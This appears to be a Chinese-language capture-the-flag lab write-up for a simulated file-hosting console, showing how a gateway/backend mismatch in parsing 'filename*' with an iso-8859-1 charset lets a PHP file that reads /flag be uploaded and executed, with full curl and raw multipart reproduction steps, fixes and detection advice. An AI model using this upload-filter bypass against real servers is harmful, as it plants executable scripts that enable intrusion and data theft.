# 第 11 关 · Lantern Cloud 文件托管

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与 CDN 控制台，按 Parse Dashboard 信息架构自建） |
| 栈 | Node.js 22（入口网关 + 入库服务，同容器双端口）+ PHP 8.3.35 / Apache（分享站点运行时） |
| 镜像 | `upload-labs-next/lantern-11:1`、`upload-labs-next/lantern-edge:1` |
| 端口 | 应用 `127.0.0.1:8111 → 8080`；分享站点 `127.0.0.1:9111 → 80`；入库服务仅容器内 `127.0.0.1:8081` |
| 测试端口 | `LAB_PORT=18111`、`LAB_EDGE_PORT=19111` |
| flag | 分享站点容器 `/flag`，444 root；由 `LAB_FLAG` 注入 |
| 验收 | `bash systems/lantern-cloud/levels/11-file-hosting/checks/solve.sh`，30 项断言全部通过 |

## 2. 环境与启动

```bash
cd upload-labs-next
LAB_PORT=18111 LAB_EDGE_PORT=19111 \
  docker compose -f systems/lantern-cloud/levels/11-file-hosting/docker/docker-compose.yaml up -d --build
# 浏览器访问 http://127.0.0.1:18111/
# 分享站点端口为 19111
docker compose -f systems/lantern-cloud/levels/11-file-hosting/docker/docker-compose.yaml down -v
```

容器约束：仅绑定回环；`mem_limit` 应用 256 MB、站点 192 MB；`cpus` 0.5/0.4；`no-new-privileges`。分享站点根目录与应用共享命名卷 `sites`，应用写入 `/srv/sites`，站点挂载到 `/var/www/html`。

自动化验收：

```bash
LAB_PORT=18111 LAB_EDGE_PORT=19111 bash systems/lantern-cloud/levels/11-file-hosting/checks/solve.sh
# 结果：30 项通过，0 项失败
```

## 3. 业务链路

1. `GET /files` 创建文件夹（`f-1`…），控制台生成 `data/objects/f-N/`。
2. `POST /api/upload` 上传文件：入口网关先检查文件类型，通过后把原始请求体转发给容器内入库服务；入库服务按自己解析出的文件名落盘。
3. 文件夹详情页显示文件名、声明类型、大小、检查状态与入库时间。
4. `POST /api/publish/f-1` 把文件夹内容复制到 `/srv/sites/s-xxxx/`，生成分享站点；分享页给出 `http://<站点>/s-xxxx/<文件名>`。
5. `GET /download/f-1/<文件名>` 始终以 `application/octet-stream` + attachment 返回原始字节，不执行。
6. 分享站点由真实 `php:8.3.35-apache` 提供，目录内 `.php` 会被执行。

正常玩家路径：创建文件夹 → 上传 PNG → 下载校验 → 发布 → 在分享站点打开图片。检查状态显示「已通过」。

## 4. 相关源码

- 入口网关策略检查：`systems/lantern-cloud/levels/11-file-hosting/src/server.js:121` `gatewayScan()`
  - 关键分支 `server.js:131`：`filename*` 声明字符集不是 UTF-8 时，策略按未识别处理，使用普通 `filename` 作为检查对象。
- 入库文件名选择：`server.js:149` `backendFilename()`，只要存在 `filename*` 就按其声明字符集解码并优先使用。
- 落盘：`server.js:160` `ingest()`，直接使用解码后的 basename 写入 `data/objects/<fid>/`。
- 发布复制：`server.js:190` `publish()`，把整个文件夹原样复制进站点根目录。
- 双服务：`server.js:354` 网关 `:8080`；`server.js:465` 入库 `:8081`（仅 `127.0.0.1`）。
- 分享站点镜像：`systems/lantern-cloud/edge/Dockerfile`、`edge/entrypoint.sh`。

共享外壳：`systems/lantern-cloud/shell/lantern.js`、`shell/assets/lantern.css`。界面证据见 `docs/evidence/parse-dashboard.md`。

## 5. 根因

同一份 `Content-Disposition` 被两个解析器按不同规则解读：

- 网关按 Go `mime.ParseMediaType` 语义，只解码 `us-ascii` / `utf-8` 的 `filename*`；`iso-8859-1` 被静默忽略，于是策略看到诱饵名 `photo.jpg` 并放行。
- 入库服务按 RFC 5987/7578 优先使用 `filename*`，把 `iso-8859-1''probe.php` 解码成 `probe.php` 落盘。
- 发布动作只复制文件，不再校验文件名；分享站点运行时执行 `.php`。

一句话：`server.js:131` 的字符集分支让 `FILES` 检查看到的文件名与 `server.js:149` 实际落盘的文件名不一致，而 `server.js:190` 把两者之间的差额原样发布到了可执行目录。

## 6. 复现步骤

前置：已创建文件夹 `f-1`。

**正常上传**

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -F 'folder=f-1' -F 'file=@photo.png;type=image/png;filename=photo.png' \
  http://127.0.0.1:18111/api/upload
# http://127.0.0.1:18111/files/f-1?uploaded=1
```

**普通脚本名被拒绝**

```bash
printf '<?php echo 1; ?>\n' > probe.php
curl -sS -o /dev/null -w '%{http_code}\n' \
  -F 'folder=f-1' -F 'file=@probe.php;type=application/octet-stream;filename=probe.php' \
  http://127.0.0.1:18111/api/upload
# 403
```

**构造双文件名请求**

```
------lantern11i
Content-Disposition: form-data; name="folder"

f-1
------lantern11i
Content-Disposition: form-data; name="file"; filename="photo.jpg"; filename*=iso-8859-1''probe.php
Content-Type: image/jpeg

<?php echo file_get_contents('/flag'); ?>
------lantern11i--
```

用原始字节提交（测试里的 `python3` 片段生成 `star-iso.bin`）：

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -H 'Content-Type: multipart/form-data; boundary=----lantern11i' \
  --data-binary @star-iso.bin http://127.0.0.1:18111/api/upload
# http://127.0.0.1:18111/files/f-1?uploaded=1
```

**两端日志（同一容器 stdout）**

```
[gateway] field=file filename="photo.jpg" filename*=iso-8859-1''probe.php decision=allow note=charset-unsupported
[ingest] folder=f-1 stored name=probe.php bytes=... 
```

**发布并访问分享站点**

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' -X POST http://127.0.0.1:18111/api/publish/f-1
# http://127.0.0.1:18111/s/s-xxxxxxxx
curl -sS "http://127.0.0.1:19111/s-xxxxxxxx/probe.php"
# flag{...}
```

**对照：托管下载不执行**

```bash
curl -sS http://127.0.0.1:18111/download/f-1/probe.php
# <?php echo file_get_contents('/flag'); ?>
```

## 7. flag 获取与验证

测试实测输出：

```
  ok   带字符集声明的文件被接受
  ok   入库文件名按扩展参数解码
  ok   入口日志记录声明文件名
  ok   入口日志记录字符集未被处理
  ok   入库日志记录实际落盘名
  ok   分享站点执行脚本并输出目标内容
  ok   托管下载返回原始内容
  ok   托管下载不执行脚本
```

分享站点返回 `<注入的 flag>`（测试注入值）。测试同时断言原始下载不含 flag。

## 8. 修复建议

1. 网关解码 `filename*` 不要依赖字符集白名单：对任何合法字符集都解码，并把 `filename` 与 `filename*` 两种读数都暴露给规则（Coraza 3.8.1 的做法），或者对声明非 UTF-8 的部件直接按严格错误拒绝。
2. 后端在落盘前做独立的扩展名允许清单，而不是只依赖上游检查；入库名统一改写为服务端生成的 ID，原始名只作为展示字段。
3. 发布前重新扫描目标目录，禁止把可执行扩展名复制进站点根目录；分享站点使用 `SetHandler default-handler` / `php_admin_flag engine off`，或改用纯静态对象存储域名。
4. 对 `Content-Disposition` 中重复参数、未知字符集记审计事件并拒绝，而不是静默回退。

## 9. 与真实来源的差异声明

- 机制依据是 Coraza 安全公告 [GHSA-3wr7-993q-jrff](https://github.com/corazawaf/coraza/security/advisories/GHSA-3wr7-993q-jrff) 与官方记录 [CVE-2026-114101](https://cveawg.mitre.org/api/cve/CVE-2026-114101)（Coraza < 3.8.1 受影响，3.8.1 修复），以及 [Coraza `internal/bodyprocessors/multipart.go`](https://raw.githubusercontent.com/corazawaf/coraza/main/internal/bodyprocessors/multipart.go)（2026-12-08 抓取）。CVE 描述与本关一致：Go 标准库只解码 `us-ascii`/`utf-8` 的 `filename*`，攻击者用 `filename*=iso-8859-1''shell.php` 让 `FILES` 规则只看到诱饵名，而后端按 RFC 5987 使用真实名。
- 本关没有运行 Coraza 3.8.0 本体，也没有使用 ModSecurity/CRS 规则；入口网关是按其语义固定复刻的 Node 解析器，解析顺序和字符集分支写在源码与测试里。不是「Coraza 二进制复现」。
- 入库端的「`filename*` 优先且接受任意字符集」用 busboy 1.6.0 实测校准：`filename="a.jpg"; filename*=iso-8859-1''shell.php` 解析结果为 `shell.php`（见本关施工记录）。
- 分享站点是真实 PHP 8.3.35/Apache，执行行为真实；应用与站点分容器、共享卷，是本靶场的部署简化，不是某云厂商的真实拓扑。
- 界面按 Parse Dashboard `alpha` 源码的侧栏/表头/斑马纹布局自建；没有取得真实后台截图，不称截图复刻。商标与官方文案未复制。

## 10. 检测与防御视角

- 审计日志应同时记录 `filename` 与 `filename*` 的原始值和解析值；两者不等即高风险事件。
- 网关与后端对同一部件的文件名读数不一致，是可检测的稳定信号：把「网关看到的名字」和「入库落盘名」做一致性校验。
- 监测发布目录中新出现的脚本扩展名；对共享托管根目录禁用 PHP 执行是兜底控制。
- 该链路的利用需要上传 + 发布两个业务动作，审计时把「发布」事件与「入库」文件名关联检查比只看上传接口更有效。
